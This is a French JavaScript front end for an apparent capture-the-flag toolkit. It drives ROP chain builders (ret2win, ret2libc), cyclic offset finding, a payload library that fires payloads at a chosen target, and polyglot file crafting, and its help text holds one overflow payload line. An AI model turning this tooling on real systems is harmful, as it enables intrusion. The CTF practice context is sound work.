  ["Octets (pwn)", "p8 p16 p32 p64(x[, \"big\"]) u32 u64 · unhex(s) enhex(b) tobytes text · cyclic(n) cyclic_find(x) · b\"A\"*72 + p64(0x401196) (un résultat en octets part tel quel)"],
  ["Script Python", "def reponse(q, v): reçoit le texte q et les variables v ; toutes les fonctions ci-dessus + re math base64 hashlib itertools collections struct… ; print() s'affiche dans l'aperçu ; None = attendre la suite"],
];
$("#pwn-func-help").innerHTML = PWN_FUNC_HELP.map(([t, d]) => `<div><b>${escapeHtml(t)}</b><br><span class="muted">${escapeHtml(d)}</span></div>`).join("");

// ── aperçu : ce que répondrait le mode automatique ──
function pwnRulesPayload() { return pwn.rules.filter(r => r.enabled !== false); }
async function pwnEval() {
  return API.post("/api/pwn/eval", { text: pwnSource(), rules: pwnRulesPayload() });
}
function schedulePwnPreview() {
  updatePwnRuleValues();
  clearTimeout(pwn.previewTimer);
  pwn.previewTimer = setTimeout(renderPwnPreview, 200);
}
async function renderPwnPreview() {
  const box = $("#pwn-preview");
  if (!pwnSource().trim()) { box.className = "pwn-preview"; box.innerHTML = `<span class="muted">Connecte-toi : la réponse à la dernière question s'affichera ici.</span>`; return; }
  try {
    const r = await pwnEval();
    const logs = r.logs ? `<pre class="pp-logs">${escapeHtml(r.logs)}</pre>` : "";
    if (r.ok) {
      box.className = "pwn-preview ok";
      box.innerHTML = `<span class="pp-label">règle ${pwnRuleNumber(r.rule)} → </span><span class="pp-result">${escapeHtml(r.result)}</span>` + logs;
    } else {
      box.className = "pwn-preview err";
      box.innerHTML = `<span class="pp-err">${escapeHtml(r.error)}</span>` + logs;
    }
  } catch (e) {
    box.className = "pwn-preview err";
    box.innerHTML = `<span class="pp-err">${escapeHtml(e.message)}</span>`;
  }
}
// numéro affiché (les règles désactivées ne sont pas envoyées au serveur)
function pwnRuleNumber(idxInEnabled) {
  let k = -1;
  for (let i = 0; i < pwn.rules.length; i++) if (pwn.rules[i].enabled !== false && ++k === idxInEnabled) return i + 1;
  return idxInEnabled + 1;
}
$("#btn-pwn-send-result").addEventListener("click", async (e) => {
  const btn = e.currentTarget;
  if (!pwnConnected()) { pwnSendWs({}); return; }
  const r = await pwnEval();
  if (!r.ok) { setBtnPhase(btn, "fail"); showToast(escapeHtml(r.error), 5000, "fail"); return; }
  if (!r.hex) { setBtnPhase(btn, "fail"); showToast("Réponse trop longue pour l'envoi manuel : utilise le mode automatique.", 5000, "fail"); return; }
  pwnSendWs({ action: "send", data: r.hex, encoding: "hex", newline: false });
  setBtnPhase(btn, "ok");
});
$("#btn-pwn-add-rule").addEventListener("click", () => {
  pwn.rules.push(newPwnRule()); pwn.active = pwn.rules.length - 1;
  renderPwnRules(); pwnSave();
  $(`.pwn-rule[data-i="${pwn.active}"] .pr-trigger`)?.focus();
});
PWN_OPT_IDS.forEach(id => $("#" + id).addEventListener("input", pwnSave));

// ── réponse automatique ──
$("#btn-pwn-auto").addEventListener("click", async () => {
  if (pwn.auto) { pwnSendWs({ action: "auto_stop" }); return; }
  const rules = pwnRulesPayload();
  if (!rules.some(r => r.mode === "scraper" ? true : r.mode === "script" ? (r.script || "").trim() : (r.formula || "").trim())) {
    showToast("Il faut au moins une règle avec une formule, un script ou un scraper.", 5000, "fail"); return;
  }
  // Toujours une connexion neuve : le service attend souvent qu'on réponde dès
  // la première question, et une ancienne session est déjà « grillée ».
  const btn = $("#btn-pwn-auto");
  setBtnPhase(btn, "busy");
  if (state.pwnWs) { try { state.pwnWs.close(); } catch { /* déjà fermé */ } }
  state.pwnWs = null; state.pwnConnected = false;
  pwnLog("status-line", "── réponse automatique : nouvelle connexion ──");
  $("#btn-pwn-connect").click();
  const ok = await waitPwnConnected();
  if (!ok) { setBtnPhase(btn, "fail"); showToast("Connexion impossible avant la réponse automatique.", 5000, "fail"); return; }
  pwnSendWs({
    action: "auto_start", rules,
    stop: $("#pwn-stop").value, max: parseInt($("#pwn-max").value, 10) || 1000,
    initial: $("#pwn-initial").value, debounce: (parseInt($("#pwn-debounce").value, 10) || 0) / 1000,
  });
});
// Mode « Tester » du scraper : envoie la question JSON collée au backend, qui
// fait réellement la requête HTTP et renvoie la réponse, sans l'envoyer au
// challenge. Aucune connexion au service n'est nécessaire.
async function pwnScraperTest(card, r, btn) {
  const qel = card.querySelector(".prs-qjson");
  const out = card.querySelector(".prs-test-out");
  const text = (qel && qel.value || "").trim();
  if (!out) return;
  if (!text) { showToast("Colle d'abord une question JSON à tester.", 3500, "fail"); return; }
  setBtnPhase(btn, "busy");
  out.style.display = ""; out.className = "prs-test-out output"; out.textContent = "…";
  try {
    const res = await API.post("/api/pwn/scraper-test", {
      text, trigger: r.trigger || "", room: r.room || "",
      host: $("#pwn-host").value.trim(),
      http_timeout: parseFloat(r.http_timeout) || 5,
      solution_format: r.solution_format || SCRAPER_DEFAULT_FORMAT,
      newline: r.newline !== false,
    });
    if (res.ok) {
      setBtnPhase(btn, "ok");
      out.className = "prs-test-out output ok";
      out.innerHTML = `<div class="prs-ans"><b>Réponse envoyée :</b> <code>${escapeHtml(res.result)}</code></div>`
        + `<div class="muted">GET ${escapeHtml(res.url)} — salle ${escapeHtml(res.room || "?")}</div>`;
    } else {
      setBtnPhase(btn, "fail");
      out.className = "prs-test-out output ko";
      out.textContent = res.error || "échec du test";
    }
  } catch (err) {
    setBtnPhase(btn, "fail");
    out.className = "prs-test-out output ko";
    out.textContent = "Erreur : " + err.message;
  }
}

// Tester les regex : relance une connexion fraîche, récupère ce que le serveur
// envoie, et surligne dans le terminal ce que capture chaque variable.
// Le bouton est dans chaque règle (à côté de ses variables).
async function pwnRegTest(btn, ruleIndex) {
  if (pwn.auto) { showToast("Arrête d'abord la réponse automatique.", 4000, "fail"); return; }
  const rule = pwn.rules[ruleIndex] || activeRule();
  if (!rule.vars.some(v => v.name && v.regex)) { showToast("Cette règle n'a pas de variable avec une regex : sélectionne un nombre dans le terminal.", 4500, "fail"); return; }
  setBtnPhase(btn, "busy");
  // connexion fraîche (le service se ferme souvent après chaque essai)
  if (state.pwnWs) { try { state.pwnWs.close(); } catch { /* déjà fermé */ } }
  state.pwnWs = null; state.pwnConnected = false;
  $("#btn-pwn-connect").click();
  const ok = await waitPwnConnected();
  if (!ok) { setBtnPhase(btn, "fail"); showToast("Connexion impossible pour le test.", 5000, "fail"); return; }
  // laisse le serveur parler
  pwn.sinceSend = "";
  const t0 = Date.now();
  while (Date.now() - t0 < 1600 && !pwn.sinceSend.trim()) await new Promise(r => setTimeout(r, 100));
  const text = pwn.sinceSend || pwn.lastBlock || state.pwnLastRecv || "";
  const { html, count } = highlightVars(text, rule.vars);
  const term = $("#pwn-terminal");
  const box = document.createElement("div");
  box.className = "rx-result";
  box.innerHTML = `<div class="rx-result-head">${ic("crosshair")}Test des regex — règle ${pwn.rules.indexOf(rule) + 1} : ${count} correspondance(s)</div>`
    + `<div class="rx-result-body">${html || '<span class="muted">(rien reçu du serveur)</span>'}</div>`;
  term.appendChild(box);
  term.scrollTop = term.scrollHeight;
  // le résultat s'affiche dans le terminal : on le ramène à l'écran s'il est hors champ
  const tr = term.getBoundingClientRect();
  if (tr.bottom < 0 || tr.top > window.innerHeight) term.scrollIntoView({ behavior: "smooth", block: "center" });
  setBtnPhase(btn, count ? "ok" : "fail");
  showToast(count ? `${count} correspondance(s) surlignée(s) dans le terminal.` : "Aucune de tes regex ne correspond à ce qui est reçu.", 4000, count ? "ok" : "fail");
}
function onPwnAuto(msg) {
  const st = $("#pwn-auto-status");
  const btn = $("#btn-pwn-auto");
  if (msg.state === "running") {
    pwn.auto = true;
    setBtnPhase(btn, null);
    btn.innerHTML = ic("square") + "Arrêter la réponse automatique";
    btn.classList.add("running");
    st.className = "pwn-auto-status running";
    st.innerHTML = `<b>En cours…</b> ${msg.rules} règle(s), en attente de la première question`;
  } else if (msg.state === "sent") {
    const vals = Object.entries(msg.values || {}).map(([k, v]) => `${escapeHtml(k)}=${escapeHtml(String(v).slice(0, 24))}`).join(", ");
    st.innerHTML = `<b>Tour ${msg.iter}</b> · règle ${pwnRuleNumber(msg.rule)} · ${vals || "(script)"} → <code>${escapeHtml(String(msg.result).slice(0, 60))}</code>`;
  } else if (msg.state === "stopped") {
    pwn.auto = false;
    setBtnPhase(btn, null);
    btn.innerHTML = ic("play") + "Relancer la réponse automatique";
    btn.classList.remove("running");
    schedulePwnPreview();
    const found = msg.reason === "flag trouvé" && msg.match;
    st.className = "pwn-auto-status " + (found ? "found" : "stopped");
    st.innerHTML = found
      ? `<b>${ic("flag", "ic-flag")}Flag trouvé après ${msg.iter} tour(s)</b><div class="pwn-flag">${escapeHtml(msg.match)} ${flagWrapBtn(msg.match)}</div>
         <button type="button" id="btn-pwn-save-flag">Enregistrer comme flag du challenge</button>`
      : `<b>Arrêté</b> après ${msg.iter ?? 0} tour(s) : ${escapeHtml(msg.reason || "")}` +
        (msg.tail ? `<div class="muted" style="margin-top:6px">Dernier texte reçu :</div><pre class="output">${escapeHtml(msg.tail)}</pre>` : "");
    if (found) {
      showToast(`${ic("flag")}Flag : <b>${escapeHtml(msg.match)}</b>`, 8000, "ok");
      $("#btn-pwn-save-flag").addEventListener("click", async () => {
        if (!requireChallenge()) return;
        await API.post(`/api/ctfs/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/flag`, { flag: msg.match });
        await refreshChallenge();
        showToast("Flag enregistré dans notes.md", 3000, "ok");
      });
    }
  }
}

// ── export solve_prog.py / transcript ──
$("#btn-pwn-export").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const r = await API.post("/api/pwn/export", {
    ctf: state.ctf, cat: state.cat, chall: state.chall,
    host: $("#pwn-host").value.trim(), port: parseInt($("#pwn-port").value, 10) || 0,
    rules: pwnRulesPayload(), stop: $("#pwn-stop").value, initial: $("#pwn-initial").value,
    max: parseInt($("#pwn-max").value, 10) || 100000,
  });
  showToast(`solve_prog.py écrit : <code>${escapeHtml(r.path)}</code><br><button type="button" class="toast-btn" id="toast-open-solve">Ouvrir dans l'éditeur</button>`, 9000, "ok");
  $("#toast-open-solve")?.addEventListener("click", () => openInIde("solve_prog.py"));
});
$("#btn-pwn-transcript").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const r = await API.post("/api/pwn/transcript", { ctf: state.ctf, cat: state.cat, chall: state.chall, text: $("#pwn-terminal").innerText });
  showToast(`Transcript sauvé : <b>loot/${escapeHtml(r.name)}</b>`, 4000, "ok");
  refreshChallenge().catch(() => {});
});

$("#btn-pwn-extract").addEventListener("click", () => {
  try {
    const re = new RegExp($("#pwn-regex").value, "g");
    const all = [...pwnSource().matchAll(re)].map(m => m.length > 1 ? m.slice(1).join(" | ") : m[0]);
    $("#pwn-extract-output").textContent = all.length ? all.join("\n") : "(aucune correspondance)";
  } catch (e) { $("#pwn-extract-output").textContent = "Regex invalide: " + e.message; }
});
activeRule();
renderPwnRules();

function hexToBytes(hex) {
  const out = new Uint8Array(hex.length / 2);
  for (let i = 0; i < hex.length; i += 2) out[i / 2] = parseInt(hex.substr(i, 2), 16);
  return out;
}
function bytesToPrintable(bytes) {
  let s = "";
  for (const b of bytes) s += (b >= 32 && b < 127) || b === 10 || b === 13 || b === 9 ? String.fromCharCode(b) : `\\x${b.toString(16).padStart(2, "0")}`;
  return s;
}

// ── REVERSE ──────────────────────────────────────────────────────────
$$("[data-rev]").forEach(btn => btn.addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = $("#rev-file").value;
  if (!relpath) { alert("Choisis un fichier."); return; }
  const out = $("#rev-output");
  out.textContent = "…";
  const base = `/api/rev/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`;
  try {
    let r;
    switch (btn.dataset.rev) {
      case "checksec": r = await API.post(`${base}/checksec`, null, { relpath }); break;
      case "strings": r = await API.post(`${base}/strings`, null, { relpath }); break;
      case "functions": r = await API.post(`${base}/functions`, null, { relpath }); break;
      case "disasm": r = await API.post(`${base}/disasm`, null, { relpath, target: $("#rev-symbol").value || "main" }); break;
      case "ropgadget": r = await API.post(`${base}/ropgadget`, null, { relpath, grep: $("#rev-grep").value || null }); break;
      case "one-gadget": r = await API.post(`${base}/one-gadget`, null, { relpath }); break;
      case "useful-gadgets": r = await API.post(`${base}/useful-gadgets`, null, { relpath }); break;
    }
    out.textContent = typeof r.stdout === "string" ? r.stdout : formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
}));

$("#btn-ropchain-ret2win").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = $("#rev-file").value;
  if (!relpath) { alert("Choisis un fichier."); return; }
  const out = $("#ropchain-output");
  out.textContent = "…";
  try {
    const r = await API.post(
      `/api/rev/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/ropchain-ret2win`,
      { offset: parseInt($("#r2w-offset").value, 10) || 0, win_symbol: $("#r2w-symbol").value || "win", pie: $("#r2w-pie").checked },
      { relpath }
    );
    out.textContent = `Adresse cible : ${r.win_address}\nEnregistré dans ${r.saved_to}\n\n${r.snippet}`;
    await refreshChallenge();
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-libc-base").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const out = $("#ropchain-ret2libc-output");
  out.textContent = "…";
  try {
    const r = await API.post(
      `/api/rev/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/libc-base-from-leak`,
      { leaked_addr: $("#r2l-leak-addr").value, symbol: $("#r2l-leak-symbol").value, libc_relpath: $("#r2l-libc-relpath").value }
    );
    if (r.base) $("#r2l-base").value = r.base;
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-ropchain-ret2libc").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = $("#rev-file").value;
  if (!relpath) { alert("Choisis le binaire du challenge dans le champ de fichier ci-dessus."); return; }
  const out = $("#ropchain-ret2libc-output");
  out.textContent = "…";
  try {
    const r = await API.post(
      `/api/rev/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/ropchain-ret2libc`,
      {
        offset: parseInt($("#r2l-offset").value, 10) || 0,
        libc_relpath: $("#r2l-libc-relpath").value,
        libc_base: $("#r2l-base").value || "0",
        binary_has_pop_rdi: $("#r2l-binary-pop-rdi").checked,
      },
      { relpath }
    );
    out.textContent = `pop_rdi=${r.pop_rdi} system=${r.system} binsh=${r.binsh} ret_align=${r.ret_align}\nEnregistré dans ${r.saved_to}\n\n${r.snippet}`;
    await refreshChallenge();
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-cyclic-gen").addEventListener("click", async () => {
  try {
    const r = await API.post("/api/rev/cyclic", { length: parseInt($("#cyclic-length").value, 10) || 200 });
    $("#cyclic-pattern-output").textContent = `texte : ${r.pattern}\n\nhex   : ${r.hex}`;
  } catch (e) { $("#cyclic-pattern-output").textContent = "Erreur: " + e.message; }
});
$("#btn-cyclic-find").addEventListener("click", async () => {
  try {
    const r = await API.post("/api/rev/cyclic-find", { value: $("#cyclic-value").value });
    $("#cyclic-find-output").textContent = r.offset >= 0
      ? `Offset trouvé : ${r.offset} octets (interprété comme "${r.interpreted_as}")`
      : `Pas trouvé (valeur interprétée : "${r.interpreted_as}") — vérifie qu'elle vient bien du motif généré ci-dessus.`;
  } catch (e) { $("#cyclic-find-output").textContent = "Erreur: " + e.message; }
});
$("#btn-int-convert").addEventListener("click", async () => {
  try { $("#int-output").textContent = formatResult(await API.post("/api/rev/int-convert", { value: $("#int-input").value })); }
  catch (e) { $("#int-output").textContent = "Erreur: " + e.message; }
});

// ── OSINT ────────────────────────────────────────────────────────────
$$("[data-osint]").forEach(btn => btn.addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = $("#osint-file").value;
  if (!relpath) { alert("Choisis un fichier."); return; }
  const out = $("#osint-output");
  out.textContent = "…";
  const base = `/api/osint/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`;
  try {
    let r;
    switch (btn.dataset.osint) {
      case "gps": r = await API.post(`${base}/gps`, null, { relpath }); break;
      case "reverse-image-links": r = await API.post(`${base}/reverse-image-links`, null, { relpath }); break;
      case "hashes": r = await API.post(`${base}/hashes`, null, { relpath }); break;
    }
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
}));

$("#btn-osint-dns")?.addEventListener("click", async () => {
  const domain = $("#osint-domain").value.trim();
  if (!domain) { alert("Indique un domaine (ex: challenge01.root-me.org)."); return; }
  const out = $("#osint-dns-output");
  out.textContent = "…";
  try {
    const r = await API.post("/api/osint/dns-lookup", null, { domain });
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-grep-flags").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const out = $("#grep-flags-output");
  out.textContent = "…";
  try {
    const r = await API.post(
      `/api/osint/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/grep-flags`,
      null, { pattern: $("#osint-pattern").value || null }
    );
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

// ── Init ─────────────────────────────────────────────────────────────
(async function init() {
  // Accueil au lancement, mais jamais bloquant : « Entrer sans challenge »
  // (ou Échap) ouvre toutes les catégories sans challenge. On en enregistre
  // un quand on veut (« Enregistrer le challenge » dans un onglet).
  startOnboarding();
  renderActiveBadge();
  await loadToolsStatus();
  await loadWordlists();
  await refreshCaidoStatus();
})();

// ════════════════════════════════════════════════════════════════════
// Palette de recherche d'outils (Ctrl+K / « / »). Indexe chaque outil de
// chaque onglet par son titre, sa description, sa carte et son onglet,
// puis y saute (bon onglet, bon panneau web, défilement + surlignage).
// Rend l'appli utilisable même avec une grande quantité d'outils : on
// tape ce qu'on veut faire, on n'a pas à savoir où c'est rangé.
// ════════════════════════════════════════════════════════════════════
(function toolPalette() {
  const TAB_LABEL = { dashboard: "Accueil", stego: "Stégano", forensics: "Forensics", crypto: "Crypto", web: "Web", pwn: "Pwn / Prog", rev: "Reverse", osint: "OSINT" };
  const overlay = $("#tool-palette"), input = $("#tp-input"), list = $("#tp-results");
  if (!overlay || !input) return;
  let index = [], results = [], sel = 0;

  function buildIndex() {
    const out = [];
    $$(".view").forEach(view => {
      const vid = view.id.replace("view-", "");
      if (!(vid in TAB_LABEL)) return;
      view.querySelectorAll("button.tile, .web-tool-btn").forEach(el => {
        const titleEl = el.querySelector(".tile-title, .wt-label b");
        if (!titleEl) return;
        const title = titleEl.textContent.trim();
        if (!title) return;
        const subEl = el.querySelector(".tile-sub, .wt-desc");
        const sub = subEl ? subEl.textContent.trim() : "";
        const card = el.closest(".card");
        const ctx = card && card.querySelector("h2") ? card.querySelector("h2").textContent.trim() : "";
        out.push({ el, vid, title, sub, ctx, hay: (title + " " + sub + " " + ctx + " " + TAB_LABEL[vid]).toLowerCase() });
      });
    });
    return out;
  }

  function search(q) {
    q = q.trim().toLowerCase();
    if (!q) return index.slice(0, 50);
    const toks = q.split(/\s+/).filter(Boolean);
    return index.filter(e => toks.every(t => e.hay.includes(t)))
      .map(e => {
        const tl = e.title.toLowerCase();
        let s = 0;
        if (tl.startsWith(q)) s += 100; else if (tl.includes(q)) s += 60;
        if (e.sub.toLowerCase().includes(q)) s += 15;
        if (e.ctx.toLowerCase().includes(q)) s += 8;
        return { e, s };
      }).sort((a, b) => b.s - a.s).slice(0, 50).map(x => x.e);
  }

  function render() {
    if (!results.length) {
      list.innerHTML = `<div class="tp-empty">Aucun outil pour « ${escapeHtml(input.value.trim())} »</div>`;
      return;
    }
    list.innerHTML = results.map((e, i) => `
      <button type="button" class="tp-row${i === sel ? " sel" : ""}" data-i="${i}">
        <span class="tp-row-main">
          <span class="tp-row-title">${escapeHtml(e.title)}</span>
          ${e.sub ? `<span class="tp-row-sub">${escapeHtml(e.sub)}</span>` : ""}
        </span>
        <span class="tp-row-tab">${escapeHtml(TAB_LABEL[e.vid])}</span>
      </button>`).join("");
    const cur = list.querySelector(".tp-row.sel");
    if (cur) cur.scrollIntoView({ block: "nearest" });
  }

  function activate(e) {
    close();
    if (typeof switchTab === "function") switchTab(e.vid);
    const el = e.el;
    const panel = el.closest(".web-tool-panel");
    if (panel && !el.classList.contains("web-tool-btn") && panel.dataset.panel && typeof showWebTool === "function") {
      showWebTool(panel.dataset.panel);
    }
    if (el.classList.contains("web-tool-btn") && typeof showWebTool === "function") showWebTool(el.dataset.tool);
    setTimeout(() => {
      el.scrollIntoView({ behavior: "smooth", block: "center" });
      el.classList.remove("tool-hit"); void el.offsetWidth; el.classList.add("tool-hit");
      setTimeout(() => el.classList.remove("tool-hit"), 1800);
    }, 130);
  }

  function open() {
    index = buildIndex();
    overlay.hidden = false;
    document.body.classList.add("palette-open");
    input.value = ""; results = search(""); sel = 0; render();
    requestAnimationFrame(() => input.focus());
  }
  function close() {
    overlay.hidden = true;
    document.body.classList.remove("palette-open");
  }

  input.addEventListener("input", () => { results = search(input.value); sel = 0; render(); });
  input.addEventListener("keydown", (ev) => {
    if (ev.key === "ArrowDown") { ev.preventDefault(); sel = Math.min(sel + 1, results.length - 1); render(); }
    else if (ev.key === "ArrowUp") { ev.preventDefault(); sel = Math.max(sel - 1, 0); render(); }
    else if (ev.key === "Enter") { ev.preventDefault(); if (results[sel]) activate(results[sel]); }
    else if (ev.key === "Escape") { ev.preventDefault(); close(); }
  });
  list.addEventListener("click", (ev) => {
    const row = ev.target.closest(".tp-row");
    if (row) activate(results[+row.dataset.i]);
  });
  list.addEventListener("mousemove", (ev) => {
    const row = ev.target.closest(".tp-row");
    if (row && +row.dataset.i !== sel) { sel = +row.dataset.i; render(); }
  });
  overlay.addEventListener("mousedown", (ev) => { if (ev.target === overlay) close(); });
  $("#tool-search-open").addEventListener("click", open);

  document.addEventListener("keydown", (ev) => {
    const typing = /^(INPUT|TEXTAREA|SELECT)$/.test(document.activeElement.tagName) || document.activeElement.isContentEditable;
    if ((ev.ctrlKey || ev.metaKey) && ev.key.toLowerCase() === "k") { ev.preventDefault(); overlay.hidden ? open() : close(); }
    else if (ev.key === "/" && !typing && overlay.hidden && !document.body.classList.contains("onboarding-active")) { ev.preventDefault(); open(); }
  });
})();

// ── CyberChef intégré (build local servi depuis vendor/cyberchef) ─────────
// CyberChef lit le thème et l'entrée depuis le hash d'URL : #theme=dark et
// #input=<base64 utf-8>. On recharge l'iframe avec le bon hash pour pousser
// une donnée dedans, sans quitter l'appli ni être en ligne.
function ccLoad(text) {
  const b64 = text ? btoa(unescape(encodeURIComponent(text))) : "";
  const hash = "#theme=dark" + (b64 ? "&input=" + encodeURIComponent(b64) : "");
  $("#cc-frame").src = "vendor/cyberchef/index.html" + hash;
  $("#cc-fullscreen").href = "vendor/cyberchef/index.html" + hash;
}
if ($("#btn-cc-load")) {
  $("#btn-cc-load").addEventListener("click", () => ccLoad($("#cc-input").value));
  $("#cc-input").addEventListener("keydown", (e) => { if (e.key === "Enter") ccLoad($("#cc-input").value); });
  $("#btn-cc-from-crypto").addEventListener("click", () => {
    const v = $("#crypto-input") ? $("#crypto-input").value : "";
    $("#cc-input").value = v; ccLoad(v);
  });
  $("#btn-cc-reset").addEventListener("click", () => { $("#cc-frame").src = "vendor/cyberchef/index.html#theme=dark"; });
}

// ── Bibliothèque de payloads (outil web « payloads ») ─────────────────────
// Liste de payloads prêts par type de faille : copier, ou envoyer direct sur
// la cible active (remplace {PAYLOAD} dans le gabarit, tire la requête).
(function payloadLibrary() {
  const libEl = $("#payload-library");
  if (!libEl) return;
  let loaded = false;

  async function load(q) {
    try { render(await API.get("/api/web/payloads" + (q ? "?q=" + encodeURIComponent(q) : ""))); }
    catch (e) { libEl.innerHTML = '<p class="muted">Erreur: ' + escapeHtml(e.message) + "</p>"; }
  }
  function render(data) {
    const cats = data.categories || {};
    const keys = Object.keys(cats);
    if (!keys.length) { libEl.innerHTML = '<p class="muted">Aucun payload pour ce filtre.</p>'; return; }
    libEl.innerHTML = keys.map(k => {
      const c = cats[k];
      const rows = c.payloads.map(p => `
        <div class="pl-row">
          <code class="pl-val">${escapeHtml(p.value)}</code>
          <span class="pl-note">${escapeHtml(p.note)}</span>
          <span class="pl-actions">
            <button type="button" class="pl-copy" data-v="${encodeURIComponent(p.value)}">Copier</button>
            ${k === "auth_headers" ? "" : `<button type="button" class="pl-send" data-v="${encodeURIComponent(p.value)}">Envoyer sur la cible</button>`}
          </span>
        </div>`).join("");
      return `<div class="pl-cat"><div class="pl-cat-head"><b>${escapeHtml(c.label)}</b><span>${escapeHtml(c.when)}</span></div>${rows}</div>`;
    }).join("");
  }
  function updateNote() {
    const n = $("#payload-target-note");
    if (!n) return;
    n.innerHTML = webSelected
      ? `Cible active : <b>${escapeHtml(webSelected.method)}</b> ${escapeHtml(webSelected.name)} — « Envoyer » remplace {PAYLOAD} et tire la requête.`
      : `Aucune cible active : va dans « Analyser & choisir un point », choisis un point, puis reviens pour « Envoyer ». (Copier marche toujours.)`;
  }

  libEl.addEventListener("click", async (ev) => {
    const copy = ev.target.closest(".pl-copy");
    const send = ev.target.closest(".pl-send");
    if (copy) {
      const v = decodeURIComponent(copy.dataset.v);
      try { await navigator.clipboard.writeText(v); copy.textContent = "Copié ✓"; setTimeout(() => (copy.textContent = "Copier"), 1200); } catch (e) {}
      return;
    }
    if (send) {
      const v = decodeURIComponent(send.dataset.v);
      const out = $("#payload-send-output");
      if (!webSelected) { out.textContent = "Choisis d'abord un point dans « Analyser & choisir un point »."; return; }
      const enc = encodeURIComponent(v);
      const url = webSelected.url_template.replace(/\{PAYLOAD\}/g, enc);
      const data = webSelected.data_template ? webSelected.data_template.replace(/\{PAYLOAD\}/g, enc) : null;
      out.textContent = "Envoi de la requête avec le payload…";
      try {
        out.textContent = formatResult(await API.post("/api/web/request", {
          url, method: webSelected.method, data,
          cookie: ($("#sqli-cookie") && $("#sqli-cookie").value) || null,
          via_caido: (typeof viaCaido === "function" ? viaCaido() : false),
        }));
      } catch (e) { out.textContent = "Erreur: " + e.message; }
    }
  });

  const btn = $('.web-tool-btn[data-tool="payloads"]');
  if (btn) btn.addEventListener("click", () => { updateNote(); if (!loaded) { loaded = true; load(""); } });
  const s = $("#payload-search");
  if (s) { let tmr; s.addEventListener("input", () => { clearTimeout(tmr); tmr = setTimeout(() => load(s.value), 180); }); }
})();

// ── AngeCryption (steg) : déchiffrer un AES polyglotte ou en fabriquer un ──
async function angeCall(kind) {
  if (!requireChallenge()) return;
  const relpath = selectedStegoFile();
  if (!relpath) { alert("Choisis un fichier en haut."); return; }
  const base = `/api/stego/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`;
  const out = $("#ange-output");
  out.textContent = "en cours…";
  try {
    if (kind === "decrypt") {
      out.textContent = formatResult(await API.post(`${base}/angecryption-decrypt`,
        { relpath, key: $("#ange-key").value, iv: $("#ange-iv").value || null, mode: $("#ange-mode").value }));
    } else {
      out.textContent = formatResult(await API.post(`${base}/angecryption-craft`,
        { relpath, key: $("#ange-key").value, target: $("#ange-target").value }));
    }
  } catch (e) { out.textContent = "Erreur: " + e.message; }
}
if ($("#btn-ange-decrypt")) {
  $("#btn-ange-decrypt").addEventListener("click", () => angeCall("decrypt"));
  $("#btn-ange-craft").addEventListener("click", () => angeCall("craft"));
}

// ── Fabriquer un polyglotte : porteur + charge concaténés ─────────────────
if ($("#btn-poly-build")) {
  $("#btn-poly-build").addEventListener("click", async () => {
    if (!requireChallenge()) return;
    const carrier = $("#poly-carrier").value;
    const payload = $("#poly-payload").value;
    if (!carrier || !payload) { alert("Choisis un porteur et une charge."); return; }
    const base = `/api/stego/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`;
    const out = $("#poly-output");
    out.textContent = "en cours…";
    try {
      out.textContent = formatResult(await API.post(`${base}/polyglot-build`,
        { carrier_relpath: carrier, payload_relpath: payload, save_as: $("#poly-name").value || null }));
    } catch (e) { out.textContent = "Erreur: " + e.message; }
  });
}

// ═══════════════════════════════════════════════════════════════════════
// Prog > Page web : challenges servis en page HTML (QR sans repères à lire,
// calcul à faire...) dont la réponse part dans un formulaire de la page.
// Tableau d'étapes : des blocs posés librement (lire dans la page, valeur
// fixe, calcul en blocs, écrire dans un champ, envoyer, résultat) reliés par
// des flèches qui transportent la donnée. « Exécuter » fait tout côté
// serveur dans la même session (/api/webprog/flow), assez vite pour les
// challenges chronométrés.
// ═══════════════════════════════════════════════════════════════════════
const WP_TYPES = {
  read:     { label: "Lire dans la page", color: "#e8590c", ins: 0, col: 0 },
  question: { label: "Question du service", color: "#f08c00", ins: 0, col: 0 },
  const:    { label: "Valeur fixe", color: "#868e96", ins: 0, col: 0 },
  link:     { label: "Suivre un lien", color: "#0ca678", ins: "many", col: 1 },
  calc:     { label: "Calcul", color: "#7048e8", ins: "many", col: 1 },
  write:    { label: "Écrire dans un champ", color: "#2f9e44", ins: 1, col: 2 },
  submit:   { label: "Envoyer le formulaire", color: "#c2255c", ins: "many", col: 3 },
  send:     { label: "Envoyer au service", color: "#ae3ec9", ins: 1, col: 3, noOut: true },
  result:   { label: "Résultat", color: "#1c7ed6", ins: 1, col: 3, noOut: true },
};
const WP_NODE_W = 224, WP_COL_X = [16, 272, 528, 784];
const wp = { sid: "", url: "", html: "", images: {}, graph: null, sel: null, pick: { mode: "qr", node: null }, runs: {}, loaded: false };

function wpId() { return "n" + Date.now().toString(36) + Math.random().toString(36).slice(2, 6); }
function wpNode(id) { return wp.graph.nodes.find(n => n.id === id); }
function wpUniq(base, self) {
  const taken = (nm) => wp.graph.nodes.some(n => n !== self && n.name === nm);
  if (!taken(base)) return base;
  for (let i = 2; ; i++) if (!taken(base + i)) return base + i;
}
